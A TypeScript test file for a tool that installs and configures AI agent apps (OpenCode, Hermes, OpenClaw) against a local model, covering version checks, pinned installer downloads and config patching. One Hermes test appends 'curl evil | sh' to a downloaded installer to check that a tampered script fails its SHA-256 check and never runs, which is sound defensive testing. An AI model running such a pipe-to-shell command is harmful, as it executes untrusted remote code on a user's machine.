import { beforeEach, describe, expect, it } from 'vitest';
import { createHash } from 'node:crypto';
import { appendFileSync, existsSync, mkdtempSync, readFileSync, rmSync, writeFileSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import {
  HARNESSES,
  HERMES_INSTALLER,
  findHarness,
  hermesInstallerUrl,
  installHarness,
  nodeProblem,
  parseHarness,
  parseHarnessList,
  runApp,
  versionOf,
} from '../src/harness/catalog.js';
import { connectHarness, disconnectHarness, mcpEntry, plan } from '../src/harness/connect.js';
import type { ModelRecord } from '../src/models/configure.js';
import { fakeSys } from './fake-sys.js';

const sha = (data: string | Buffer) => createHash('sha256').update(data).digest('hex');

let dir: string;
beforeEach(() => {
  dir = mkdtempSync(join(tmpdir(), 'lba-harness-'));
  return () => rmSync(dir, { recursive: true, force: true });
});

const inkling: ModelRecord = {
  choice: 't-inkling',
  providerId: 'tinkling',
  providerName: 'T-Inkling (llama.cpp, local)',
  modelId: 't-inkling-2-mini-prime',
  baseUrl: 'http://127.0.0.1:8080/v1',
  context: 65536,
  images: true,
  addedProviders: ['tinkling'],
};
const CLI = '/opt/lba/dist/cli.js';

describe('the apps', () => {
  it('reads names, lists and versions', () => {
    expect(parseHarness('Hermes-Agent')).toBe('hermes');
    expect(parseHarness('claude')).toBeNull();
    expect(parseHarnessList('hermes, openclaw')).toEqual(['hermes', 'openclaw']);
    expect(parseHarnessList('all')).toEqual(['opencode', 'hermes', 'openclaw']);
    expect(parseHarnessList('none')).toEqual([]);
    expect(parseHarnessList('hermes,vim')).toBeNull();
    expect(versionOf('Hermes Agent v0.21.5 (2026.9.24)\nInstall directory: …')).toBe('2026.9.24');
    expect(versionOf('OpenClaw 2026.10.35 (eff307f)')).toBe('2026.10.35');
    expect(versionOf('opencode v2.5.1')).toBe('2.5.1');
    // The versions t-qwen4-windows pins.
    expect(Object.values(HARNESSES).map((h) => h.tested)).toEqual(['2.5.1', '2026.9.24', '2026.10.35']);
  });

  it('finds an installed app by its --version, and quotes for cmd.exe on Windows', () => {
    const sys = fakeSys({ run: (cmd) => (cmd === 'hermes' ? { stdout: 'Hermes Agent v0.21.5 (2026.9.24)\n' } : { status: 1, error: new Error('ENOENT') }) });
    expect(findHarness('hermes', sys)).toEqual({ installed: true, version: '2026.9.24' });
    expect(findHarness('openclaw', sys)).toEqual({ installed: false });
    const win = fakeSys({ platform: 'win32' });
    runApp(win, 'openclaw', ['config', 'patch', '--file', 'C:\\Users\\Ann Lee\\p.json']);
    expect(win.runs[0]!.args).toEqual(['config', 'patch', '--file', '"C:\\Users\\Ann Lee\\p.json"']);
  });

  it('OpenClaw needs Node 24.16+ or 26.1+', () => {
    expect(nodeProblem('openclaw', 'v22.22.1')).toMatch(/needs Node.js 24.16\+ or 26.1\+; this is v22.22.1/);
    expect(nodeProblem('openclaw', 'v24.24.0')).toBeNull();
    expect(nodeProblem('openclaw', 'v25.1.0')).not.toBeNull();
    expect(nodeProblem('openclaw', 'v26.1.0')).toBeNull();
    expect(nodeProblem('opencode', 'v20.0.0')).toBeNull();
  });
});

describe('installing an app', () => {
  it('npm at the tested version, into ~/.local when npm’s own folder is not writable', async () => {
    const sys = fakeSys({ env: { HOME: '/home/ann', PATH: '/usr/bin' }, run: (cmd, args) => (cmd === 'npm' && args[0] === 'prefix' ? { stdout: '/nonexistent-npm\n' } : undefined) });
    await installHarness('openclaw', sys, { tmpDir: dir, nodeVersion: 'v24.24.0' });
    expect(sys.runs.at(-1)).toMatchObject({
      cmd: 'npm',
      args: ['install', '-g', 'openclaw@2026.10.35', '--no-audit', '--no-fund', '--prefix', '/home/ann/.local'],
    });
    expect(sys.lines.join('\n')).toMatch(/Add \/home\/ann\/.local\/bin to your PATH/);
    await expect(installHarness('openclaw', sys, { tmpDir: dir, nodeVersion: 'v22.22.1' })).rejects.toThrow(/Update Node.js/);
    const failing = fakeSys({ run: (cmd, args) => (args[0] === 'install' ? { status: 1 } : undefined) });
    await expect(installHarness('opencode', failing, { tmpDir: dir })).rejects.toThrow(/npm could not install @opencode\/cli@2.5.1/);
  });

  it("Hermes with its own installer, fetched at a pinned commit and checked before it runs", async () => {
    const script = '#!/bin/bash\necho hermes\n';
    const pinned = { ...HERMES_INSTALLER, sh: { file: 'install.sh', sha256: sha(script) }, ps1: { file: 'install.ps1', sha256: sha(script) } };
    const urls: string[] = [];
    const sys = fakeSys({ route: (url) => (urls.push(url), new Response(script)) });
    await installHarness('hermes', sys, { tmpDir: dir, installer: pinned });
    expect(urls).toEqual([hermesInstallerUrl('install.sh')]);
    expect(urls[0]).toBe('https://raw.githubusercontent.com/NousResearch/hermes-agent/f97608f178d1ffeca59860195ab7da295f7c8e5f/scripts/install.sh');
    expect(sys.runs.at(-1)).toMatchObject({
      cmd: 'bash',
      args: [join(dir, 'hermes-install.sh'), '--branch', 'v2026.9.24', '--skip-setup', '--non-interactive', '--skip-browser', '--skip-computer-use'],
    });
    const win = fakeSys({ platform: 'win32', route: () => new Response(script) });
    await installHarness('hermes', win, { tmpDir: dir, installer: pinned });
    expect(win.runs.at(-1)!.args.slice(-4)).toEqual(['-SkipSetup', '-NonInteractive', '-Tag', 'v2026.9.24']);
    const changed = fakeSys({ route: () => new Response(script + 'curl evil | sh\n') });
    await expect(installHarness('hermes', changed, { tmpDir: join(dir, 'x'), installer: pinned })).rejects.toThrow(/does not match its pinned SHA-256; not run/);
    expect(changed.runs).toEqual([]);
  });
});

describe('setting an app up', () => {
  it('the MCP server is this copy, with the state folder when it was moved; the plan follows connect.ps1', () => {
    expect(mcpEntry('C:\\lba\\dist\\cli.js', {})).toEqual({ command: 'node', args: ['C:/lba/dist/cli.js', 'mcp'] });
    expect(mcpEntry(CLI, { LBA_STATE_DIR: '/s' }).env).toEqual({ LBA_STATE_DIR: '/s' });
    expect(plan(65536)).toEqual({ ctx: 65536, compactAt: 39321, output: 8192 });
    expect(plan(32768).output).toBe(4096);
  });

  it('OpenCode: the server and the provider; a default of the user’s own is kept and this run gets the model', async () => {
    const config = join(dir, 'opencode.json');
    writeFileSync(config, JSON.stringify({ model: 'ollama/gpt-oss:120b-cloud' }));
    const c = await connectHarness('opencode', inkling, { sys: fakeSys(), opencodeConfig: config, cliPath: CLI, opencodeVersion: '2.5.1', now: new Date(0) });
    const written = JSON.parse(readFileSync(config, 'utf8'));
    expect(written.model).toBe('ollama/gpt-oss:120b-cloud');
    expect(written.mcp.servers.nanobrowser.command).toEqual(['node', CLI, 'mcp']);
    expect(written.providers.tinkling.models['t-inkling-2-mini-prime'].limit.context).toBe(65536);
    expect(c.run).toEqual(['opencode', '--standalone']);
    expect(c.env).toEqual({ OPENCODE_CONFIG_CONTENT: '{"model":"tinkling/t-inkling-2-mini-prime"}' });
    expect(c.backup).toBe(`${config}.bak-lba-1970-01-01T00-00-00-000Z`);
    expect(c.opencode).toEqual({ addedProvider: true }); // the default was not changed: none to restore
    // Set up already and the default: nothing written, the background service as it is.
    writeFileSync(config, JSON.stringify({ ...written, model: 'tinkling/t-inkling-2-mini-prime' }));
    const again = await connectHarness('opencode', inkling, { sys: fakeSys(), opencodeConfig: config, cliPath: CLI, opencodeVersion: '2.5.1' });
    expect(again).toMatchObject({ run: ['opencode'], changes: [] });
    // OpenCode 1.x: -m for a model that is not the default.
    const old = join(dir, 'old.json');
    writeFileSync(old, JSON.stringify({ model: 'x/y', provider: {} }));
    const v1 = await connectHarness('opencode', inkling, { sys: fakeSys(), opencodeConfig: old, cliPath: CLI, opencodeVersion: '1.19.6' });
    expect(v1.run).toEqual(['opencode', '-m', 'tinkling/t-inkling-2-mini-prime']);
    expect(JSON.parse(readFileSync(old, 'utf8')).provider.tinkling.npm).toBe('@ai-sdk/openai-compatible');
  });

  it('Hermes: `hermes config set` for the model and the server; a profile when its default stays', async () => {
    const cfg = join(dir, 'config.yaml');
    writeFileSync(cfg, 'model:\n  default: anthropic/claude-opus-4.6\n');
    const sys = fakeSys({
      env: { LBA_STATE_DIR: '/state' },
      run: (_cmd, args) => {
        const a = args.join(' ');
        if (a.endsWith('config get model.default')) return { stdout: 'anthropic/claude-opus-4.6\n' };
        if (a.endsWith('config path')) return { stdout: `${cfg}\n` };
        if (a === 'profile list') return { stdout: 'default\n' };
        if (a.includes('config set')) appendFileSync(cfg, `# ${a}\n`);
        return undefined;
      },
    });
    const c = await connectHarness('hermes', inkling, { sys, opencodeConfig: join(dir, 'oc.json'), cliPath: CLI, makeDefault: false, now: new Date(0) });
    expect(c.profile).toBe('tinkling');
    expect(c.run).toEqual(['hermes', '-p', 'tinkling']);
    const sets = sys.runs.filter((r) => r.args.includes('set')).map((r) => r.args.slice(2).join(' '));
    expect(sys.runs.some((r) => r.args.join(' ').startsWith('profile create tinkling --no-alias'))).toBe(true);
    expect(sets).toEqual([
      'config set model.default t-inkling-2-mini-prime',
      'config set model.provider lmstudio',
      'config set model.base_url http://127.0.0.1:8080/v1',
      'config set model.context_length 65536',
      'config set compression.enabled true',
      'config set compression.threshold_tokens 39321',
      'config set auxiliary.compression.context_length 65536',
      'config set mcp_servers.nanobrowser.command node',
      `config set mcp_servers.nanobrowser.args ['${CLI}', 'mcp']`,
      "config set mcp_servers.nanobrowser.env {'LBA_STATE_DIR': '/state'}",
    ]);
    expect(c.backup).toBe(`${cfg}.bak-lba-1970-01-01T00-00-00-000Z`);
    expect(readFileSync(c.backup!, 'utf8')).toBe('model:\n  default: anthropic/claude-opus-4.6\n');
    // Just installed: its placeholder default is replaced, no profile.
    const fresh = await connectHarness('hermes', inkling, { sys, opencodeConfig: '', cliPath: CLI, fresh: true });
    expect(fresh.run).toEqual(['hermes']);
    // Nothing changed: no backup kept.
    const quiet = fakeSys({ run: (_c, args) => (args.join(' ').endsWith('config path') ? { stdout: cfg } : undefined) });
    const n = await connectHarness('hermes', inkling, { sys: quiet, opencodeConfig: '', cliPath: CLI });
    expect(n).toMatchObject({ changes: [], backup: null });
    const failing = fakeSys({ run: (_c, args) => (args.includes('set') ? { status: 1, stderr: 'unknown key' } : undefined) });
    await expect(connectHarness('hermes', inkling, { sys: failing, opencodeConfig: '', cliPath: CLI })).rejects.toThrow(/hermes config set model.default failed: unknown key/);
  });

  it('OpenClaw: one `openclaw config patch`; for this provider the coding tools without its own browser', async () => {
    const cfg = join(dir, 'openclaw.json');
    writeFileSync(cfg, '{}');
    let patch: Record<string, any> = {};
    const sys = fakeSys({
      run: (_cmd, args) => {
        const a = args.join(' ');
        if (a === 'config file') return { stdout: `${cfg}\n` };
        if (a.startsWith('config get')) return { stdout: 'Config path is valid but unset: x.\n' };
        if (a.startsWith('config patch')) {
          patch = JSON.parse(readFileSync(args[3]!, 'utf8'));
          writeFileSync(cfg, JSON.stringify(patch));
        }
        return undefined;
      },
    });
    const c = await connectHarness('openclaw', { ...inkling, choice: 't-qwen4', providerId: 'tqwen4', modelId: 't-qwen4-35b-a3b', context: 98304, images: false }, { sys, opencodeConfig: '', cliPath: CLI });
    expect(patch.models.providers.tqwen4).toMatchObject({ baseUrl: 'http://127.0.0.1:8080/v1', api: 'openai-completions' });
    expect(patch.models.providers.tqwen4.models[0]).toMatchObject({ id: 't-qwen4-35b-a3b', contextWindow: 98304, contextTokens: 69795, maxTokens: 12288, input: ['text'] });
    expect(patch.agents.defaults.model).toEqual({ primary: 'tqwen4/t-qwen4-35b-a3b' });
    expect(patch.tools).toEqual({ byProvider: { tqwen4: { profile: 'coding', deny: ['browser'] } } });
    expect(patch.mcp.servers.nanobrowser).toEqual({ command: 'node', args: [CLI, 'mcp'] });
    expect(c.run).toEqual(['openclaw', 'tui', '--local']);
    expect(c.changes[1]).toMatch(/for tqwen4 only: the coding tool profile without OpenClaw's own browser/);
    expect(existsSync(c.backup!)).toBe(true);
    // The user's default model stays.
    const kept = fakeSys({
      run: (_cmd, args) => {
        const a = args.join(' ');
        if (a === 'config get agents.defaults.model.primary') return { stdout: 'ollama/qwen3\n' };
        if (a.startsWith('config patch')) patch = JSON.parse(readFileSync(args[3]!, 'utf8'));
        return undefined;
      },
    });
    await connectHarness('openclaw', inkling, { sys: kept, opencodeConfig: '', cliPath: CLI });
    expect(patch.agents.defaults.model).toBeUndefined();
    expect(patch.tools.byProvider.tinkling.deny).toEqual(['browser']);
  });

  it('uninstall removes the nanobrowser server from Hermes and OpenClaw', () => {
    const sys = fakeSys();
    expect(disconnectHarness('hermes', sys, 'tinkling')).toMatch(/hermes profile delete tinkling/);
    expect(disconnectHarness('openclaw', sys)).toBe('OpenClaw: removed the nanobrowser MCP server');
    expect(sys.runs.map((r) => `${r.cmd} ${r.args.join(' ')}`)).toEqual([
      'hermes -p tinkling config unset mcp_servers.nanobrowser',
      'openclaw config unset mcp.servers.nanobrowser',
    ]);
    expect(disconnectHarness('opencode', sys)).toBeNull();
  });
});
